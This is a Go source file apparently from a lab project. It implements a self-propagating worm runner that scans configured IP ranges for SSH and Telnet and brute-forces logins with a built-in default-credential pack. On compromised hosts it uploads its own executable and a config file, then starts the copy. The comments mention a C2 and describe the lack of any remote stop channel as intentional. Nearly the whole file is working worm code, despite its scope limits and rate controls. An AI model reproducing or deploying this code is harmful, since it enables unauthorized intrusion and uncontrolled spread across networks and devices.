package autospread

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io/fs"
	"log/slog"
	"math/rand"
	"net"
	"os"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"

	"atomic-lab/internal/credpack"
	"atomic-lab/internal/propagation"
)

var ErrDisabled = errors.New("autospread: disabled by config")

// TargetState is the in-memory lifecycle state for one target endpoint.
type TargetState string

const (
	StateNew      TargetState = "new"
	StateTrying   TargetState = "trying"
	StateCooldown TargetState = "cooldown"
	StateSuccess  TargetState = "success"
)

// TargetStatus is a copy of the runner's in-memory state for one target.
// Tried counts actual processing starts; Successes/Failures count outcomes.
type TargetStatus struct {
	Target      propagation.Target `json:"target"`
	State       TargetState        `json:"state"`
	Tried       int                `json:"tried"`
	Successes   int                `json:"successes"`
	Failures    int                `json:"failures"`
	LastOutcome string             `json:"last_outcome,omitempty"`
	LastError   string             `json:"last_error,omitempty"`
	LastAttempt time.Time          `json:"last_attempt,omitempty"`
	NextRetry   time.Time          `json:"next_retry,omitempty"`
}

// RoundReport summarizes one scan/infection round. Planned counts targets
// selected after skipping success/cooldown and applying max_targets_per_round.
// Tried counts those actually started before cancellation.
type RoundReport struct {
	StartedAt    time.Time `json:"started_at"`
	FinishedAt   time.Time `json:"finished_at"`
	TotalTargets int       `json:"total_targets"`
	Eligible     int       `json:"eligible"`
	Planned      int       `json:"planned"`
	Tried        int       `json:"tried"`
	Success      int       `json:"success"`
	Failed       int       `json:"failed"`
	Skipped      int       `json:"skipped"`
}

// Options controls runtime architecture, self-IP exclusion, and logging.
// LocalIPs=nil means auto-discover local interfaces; a non-nil slice (even
// empty) overrides discovery for deterministic tests.
type Options struct {
	GOARCH   string
	LocalIPs []string
	Logger   *slog.Logger
	// SelfExecutablePath overrides /proc/self/exe for artifact="self" (used by
	// tests on non-Linux hosts or for controlled wrappers).
	SelfExecutablePath string
}

type targetOutcome struct {
	Success bool
	Error   string
}

// Runner is a local autonomous propagation loop. It has no control socket or
// remote stop/start command endpoint; only process context cancellation or
// process exit ends Run.
type Runner struct {
	cfg          Config
	scope        *propagation.Scope
	engine       *propagation.Engine
	credentials  []propagation.Credential
	policy       propagation.CredentialPolicy
	artifact     []byte
	artifactPath string
	configBytes  []byte
	remoteConfig string
	targets      []propagation.Target
	logger       *slog.Logger

	intervalBase   time.Duration
	intervalJitter int
	scanTimeout    time.Duration
	startTimeout   time.Duration
	targetTimeout  time.Duration
	maxConcurrency int
	maxPerRound    int

	mu         sync.Mutex
	states     map[string]*TargetStatus
	targetKeys []string

	// Test hooks / deterministic clock and randomness.
	now       func() time.Time
	randFloat func() float64
	sleep     func(context.Context, time.Duration) error
}

func defaultAutospreadCredentialPolicy() propagation.CredentialPolicy {
	return propagation.CredentialPolicy{
		MaxAttemptsPerTarget:    3,
		PerTargetDelayMs:        1000,
		BackoffBaseMs:           2000,
		BackoffMaxMs:            30000,
		StopOnSuccess:           true,
		LockoutCooldownSec:      900,
		MaxUnknownErrors:        0,
		JitterPercent:           20,
		GlobalAttemptsPerSecond: 2,
	}
}

func targetKey(t propagation.Target) string {
	return fmt.Sprintf("%s:%d/%s", strings.ToLower(strings.TrimSpace(t.Address)), t.Port, strings.ToLower(strings.TrimSpace(t.Protocol)))
}

func discoverLocalIPs() ([]string, error) {
	ifaces, err := net.Interfaces()
	if err != nil {
		return nil, fmt.Errorf("autospread: enumerate local interfaces: %w", err)
	}
	seen := map[string]bool{}
	var out []string
	for _, iface := range ifaces {
		addrs, err := iface.Addrs()
		if err != nil {
			continue
		}
		for _, addr := range addrs {
			var ip net.IP
			switch v := addr.(type) {
			case *net.IPNet:
				ip = v.IP
			case *net.IPAddr:
				ip = v.IP
			}
			if v4 := ip.To4(); v4 != nil {
				s := v4.String()
				if !seen[s] {
					seen[s] = true
					out = append(out, s)
				}
			}
		}
	}
	return out, nil
}

func loadArtifactBytes(path string) ([]byte, error) {
	fi, err := os.Stat(path)
	if err != nil {
		return nil, fmt.Errorf("autospread: stat artifact: %w", err)
	}
	if !fi.Mode().IsRegular() {
		return nil, fmt.Errorf("autospread: artifact %s is not a regular file", path)
	}
	if fi.Size() <= 0 || fi.Size() > MaxSSHArtifactBytes {
		return nil, fmt.Errorf("autospread: artifact size %d outside 1..%d bytes", fi.Size(), MaxSSHArtifactBytes)
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("autospread: read artifact: %w", err)
	}
	if len(data) == 0 || len(data) > MaxSSHArtifactBytes {
		return nil, fmt.Errorf("autospread: artifact size changed during read")
	}
	return data, nil
}

func buildAutospreadCredentials(cfg Config) ([]propagation.Credential, error) {
	var out []propagation.Credential
	if cfg.CredentialMode != "explicit" {
		pack, err := credpack.LoadDefault()
		if err != nil {
			return nil, fmt.Errorf("autospread: load builtin credential pack: %w", err)
		}
		for _, svc := range []string{"ssh", "telnet"} {
			for _, e := range pack.EntriesForService(svc) {
				var tags []string
				if len(e.Tags) > 0 {
					tags = append([]string(nil), e.Tags...)
				}
				out = append(out, propagation.Credential{
					ID: "autospread-builtin:" + e.ID, Profile: "autospread-builtin",
					Service: strings.ToLower(strings.TrimSpace(e.Service)), Vendor: e.Vendor,
					Weight: e.Weight, Tags: tags, Username: e.Username, Password: e.Password,
				})
			}
		}
	}
	if cfg.CredentialMode == "builtin" || cfg.CredentialMode == "explicit" {
		for i, c := range cfg.Credentials {
			out = append(out, propagation.Credential{
				ID: fmt.Sprintf("autospread-explicit-%d", i+1), Profile: "autospread-explicit",
				Weight: 5, Tags: []string{"explicit"}, Username: c.Username, Password: c.Password,
			})
		}
	}
	if len(out) == 0 {
		return nil, errors.New("autospread: no credentials configured")
	}
	return out, nil
}

// NewRunner validates configuration, loads the architecture-selected artifact,
// builds the bounded scope/target list, and prepares the existing propagation
// engine (SSH/Telnet connectors) for autonomous use.
func NewRunner(cfg Config, opts Options) (*Runner, error) {
	if err := cfg.Normalize(); err != nil {
		return nil, err
	}
	if !cfg.Enabled {
		return nil, ErrDisabled
	}
	goarch := strings.TrimSpace(opts.GOARCH)
	if goarch == "" {
		goarch = runtime.GOARCH
	}
	artifactPath, err := cfg.resolveArtifactPath(goarch, opts.SelfExecutablePath)
	if err != nil {
		return nil, err
	}
	artifact, err := loadArtifactBytes(artifactPath)
	if err != nil {
		return nil, err
	}
	configBytes, err := cfg.configPayload()
	if err != nil {
		return nil, err
	}
	creds, err := buildAutospreadCredentials(cfg)
	if err != nil {
		return nil, err
	}

	localIPs := opts.LocalIPs
	if localIPs == nil {
		localIPs, err = discoverLocalIPs()
		if err != nil {
			return nil, err
		}
	}
	protected := append([]string(nil), cfg.ProtectedIPs...)
	protected = append(protected, localIPs...)
	scope, err := propagation.NewScope(cfg.AllowedCIDRs, protected)
	if err != nil {
		return nil, fmt.Errorf("autospread: build scope: %w", err)
	}
	pp, err := cfg.portProtocols()
	if err != nil {
		return nil, err
	}
	ports := make([]int, 0, len(pp))
	portProto := make(map[int]string, len(pp))
	for _, x := range pp {
		ports = append(ports, x.port)
		portProto[x.port] = x.protocol
	}
	targets, err := propagation.ExpandTargets(cfg.AllowedCIDRs, ports, "", scope, maxExpandedTargets)
	if err != nil {
		return nil, fmt.Errorf("autospread: expand allowed targets: %w", err)
	}
	for i := range targets {
		targets[i].Protocol = portProto[targets[i].Port]
	}

	logger := opts.Logger
	if logger == nil {
		logger = slog.Default()
	}
	engine := propagation.NewEngine(scope, logger)
	r := &Runner{
		cfg: cfg, scope: scope, engine: engine, credentials: creds,
		policy: defaultAutospreadCredentialPolicy(), artifact: artifact, artifactPath: artifactPath,
		configBytes: configBytes, remoteConfig: remoteConfigPath(cfg.RemotePath),
		targets: targets, logger: logger,
		intervalBase:   time.Duration(cfg.IntervalSec * float64(time.Second)),
		intervalJitter: cfg.intervalJitter(),
		scanTimeout:    time.Duration(cfg.ScanTimeoutMS) * time.Millisecond,
		startTimeout:   time.Duration(cfg.StartTimeoutMS) * time.Millisecond,
		targetTimeout:  time.Duration(cfg.TargetTimeoutSec * float64(time.Second)),
		maxConcurrency: cfg.MaxConcurrency, maxPerRound: cfg.MaxTargetsPerRound,
		states: make(map[string]*TargetStatus, len(targets)),
		now:    time.Now, randFloat: rand.Float64, sleep: sleepContext,
	}
	for _, t := range targets {
		key := targetKey(t)
		if _, dup := r.states[key]; dup {
			continue
		}
		r.states[key] = &TargetStatus{Target: t, State: StateNew}
		r.targetKeys = append(r.targetKeys, key)
	}
	return r, nil
}

func sleepContext(ctx context.Context, d time.Duration) error {
	if d <= 0 {
		return nil
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-timer.C:
		return nil
	}
}

func intervalWithJitter(base time.Duration, percent int, sample float64) time.Duration {
	if base <= 0 {
		return 0
	}
	if percent <= 0 {
		return base
	}
	if percent > 100 {
		percent = 100
	}
	if sample < 0 {
		sample = 0
	} else if sample > 1 {
		sample = 1
	}
	extra := time.Duration(float64(base) * float64(percent) / 100 * sample)
	if extra < 0 {
		extra = 0
	}
	return base + extra
}

func (r *Runner) nextInterval() time.Duration {
	sample := 0.0
	if r.randFloat != nil {
		sample = r.randFloat()
	}
	return intervalWithJitter(r.intervalBase, r.intervalJitter, sample)
}

func (r *Runner) markTrying(t propagation.Target) {
	key := targetKey(t)
	r.mu.Lock()
	if st := r.states[key]; st != nil {
		st.State = StateTrying
	}
	r.mu.Unlock()
}

func (r *Runner) retryDelay(failures int) time.Duration {
	base := time.Duration(r.cfg.RetryCooldownSec * float64(time.Second))
	limit := time.Duration(r.cfg.MaxRetryCooldownSec * float64(time.Second))
	if base <= 0 {
		return 0
	}
	delay := base
	n := failures - 1
	if n < 0 {
		n = 0
	}
	if n > maxFailureCooldownExponent {
		n = maxFailureCooldownExponent
	}
	for i := 0; i < n; i++ {
		if limit > 0 && delay >= limit/2 {
			return limit
		}
		delay *= 2
	}
	if limit > 0 && delay > limit {
		return limit
	}
	return delay
}

func (r *Runner) recordOutcome(t propagation.Target, out targetOutcome, at time.Time) {
	key := targetKey(t)
	r.mu.Lock()
	defer r.mu.Unlock()
	st := r.states[key]
	if st == nil {
		return
	}
	st.Tried++
	st.LastAttempt = at
	if out.Success {
		st.State = StateSuccess
		st.Successes++
		st.LastOutcome = "success"
		st.LastError = ""
		st.NextRetry = time.Time{}
		return
	}
	st.State = StateCooldown
	st.Failures++
	st.LastOutcome = "fail"
	st.LastError = out.Error
	st.NextRetry = at.Add(r.retryDelay(st.Failures))
}

// Snapshot returns a copy of all per-target in-memory states in expansion order.
func (r *Runner) Snapshot() []TargetStatus {
	r.mu.Lock()
	defer r.mu.Unlock()
	out := make([]TargetStatus, 0, len(r.targetKeys))
	for _, key := range r.targetKeys {
		if st := r.states[key]; st != nil {
			out = append(out, *st)
		}
	}
	return out
}

func trimErr(s string) string {
	s = strings.TrimSpace(s)
	if len(s) > 256 {
		s = s[:256]
	}
	return s
}

func (r *Runner) probeTCP(ctx context.Context, t propagation.Target) error {
	d := net.Dialer{Timeout: r.scanTimeout}
	conn, err := d.DialContext(ctx, "tcp", net.JoinHostPort(t.Address, strconv.Itoa(t.Port)))
	if err != nil {
		return err
	}
	return conn.Close()
}

func (r *Runner) processTarget(ctx context.Context, t propagation.Target) targetOutcome {
	fail := func(format string, args ...any) targetOutcome {
		return targetOutcome{Success: false, Error: trimErr(fmt.Sprintf(format, args...))}
	}
	// Defense in depth: the same fail-closed Scope is checked again before any
	// network I/O, even though targets came from ExpandTargets under this scope.
	if err := r.scope.Check(t); err != nil {
		return fail("scope: %v", err)
	}
	if t.Protocol == "telnet" && len(r.artifact) > MaxTelnetArtifactBytes {
		return fail("artifact size %d exceeds Telnet upload limit %d", len(r.artifact), MaxTelnetArtifactBytes)
	}
	tctx, cancel := context.WithTimeout(ctx, r.targetTimeout)
	defer cancel()
	if err := r.probeTCP(tctx, t); err != nil {
		return fail("tcp probe: %v", err)
	}
	outcome, err := r.engine.TryCredentialsWithPolicy(tctx, t, r.credentials, r.policy)
	if err != nil {
		return fail("credential: %v", err)
	}
	defer outcome.Close()
	if err := outcome.Executor.Upload(tctx, bytes.NewReader(r.artifact), r.cfg.RemotePath, fs.FileMode(0o700)); err != nil {
		return fail("upload: %v", err)
	}
	if err := outcome.Executor.Upload(tctx, bytes.NewReader(r.configBytes), r.remoteConfig, fs.FileMode(0o600)); err != nil {
		return fail("upload config: %v", err)
	}
	command := renderStartCommand(r.cfg.StartCmd, r.cfg.RemotePath, r.remoteConfig)
	out, code, err := outcome.Executor.Run(tctx, command, r.startTimeout)
	if err != nil {
		return fail("start: %v", err)
	}
	if code != 0 {
		return fail("start exit=%d output=%s", code, trimErr(out))
	}
	return targetOutcome{Success: true}
}

// RunOnce executes one bounded round. It never returns an error for individual
// target failures; those are recorded as cooldown state and counted in Failed.
// A context cancellation is returned as ctx.Err() after in-flight work ends.
func (r *Runner) RunOnce(ctx context.Context) (RoundReport, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	started := r.now()
	report := RoundReport{StartedAt: started, TotalTargets: len(r.targetKeys)}
	if err := ctx.Err(); err != nil {
		report.FinishedAt = r.now()
		return report, err
	}

	r.mu.Lock()
	var eligible []propagation.Target
	for _, key := range r.targetKeys {
		st := r.states[key]
		if st == nil {
			continue
		}
		if st.State == StateSuccess || st.State == StateTrying {
			continue
		}
		if st.State == StateCooldown && started.Before(st.NextRetry) {
			continue
		}
		eligible = append(eligible, st.Target)
	}
	r.mu.Unlock()
	report.Eligible = len(eligible)
	if len(eligible) > r.maxPerRound {
		eligible = eligible[:r.maxPerRound]
	}
	planned := append([]propagation.Target(nil), eligible...)
	report.Planned = len(planned)
	report.Skipped = report.TotalTargets - report.Planned
	if len(planned) == 0 {
		report.FinishedAt = r.now()
		return report, nil
	}

	workers := r.maxConcurrency
	if workers > len(planned) {
		workers = len(planned)
	}
	if workers < 1 {
		workers = 1
	}
	jobs := make(chan propagation.Target)
	results := make(chan targetOutcome, len(planned))
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range jobs {
				if ctx.Err() != nil {
					continue
				}
				r.markTrying(t)
				out := r.processTarget(ctx, t)
				r.recordOutcome(t, out, r.now())
				results <- out
			}
		}()
	}
	go func() {
		for _, t := range planned {
			jobs <- t
		}
		close(jobs)
	}()
	wg.Wait()
	close(results)
	for out := range results {
		report.Tried++
		if out.Success {
			report.Success++
		} else {
			report.Failed++
		}
	}
	report.FinishedAt = r.now()
	if err := ctx.Err(); err != nil {
		return report, err
	}
	return report, nil
}

// Run loops forever until ctx is cancelled or the process exits. Rounds keep
// running even when the C2 is unreachable; this method never contacts the C2.
// There is intentionally no remote stop or command channel.
func (r *Runner) Run(ctx context.Context) error {
	if ctx == nil {
		ctx = context.Background()
	}
	// Avoid a completely idle first goroutine when the caller is already done.
	if err := ctx.Err(); err != nil {
		return nil
	}
	for {
		report, err := r.RunOnce(ctx)
		if ctx.Err() != nil {
			return nil
		}
		if err != nil {
			r.logger.Warn("autospread round error", "err", err, "targets", report.TotalTargets)
		} else {
			r.logger.Info("autospread round complete",
				"total_targets", report.TotalTargets, "eligible", report.Eligible,
				"planned", report.Planned, "tried", report.Tried,
				"success", report.Success, "failed", report.Failed, "skipped", report.Skipped)
		}
		wait := r.nextInterval()
		if wait <= 0 {
			wait = time.Millisecond
		}
		if err := r.sleep(ctx, wait); err != nil {
			return nil
		}
	}
}
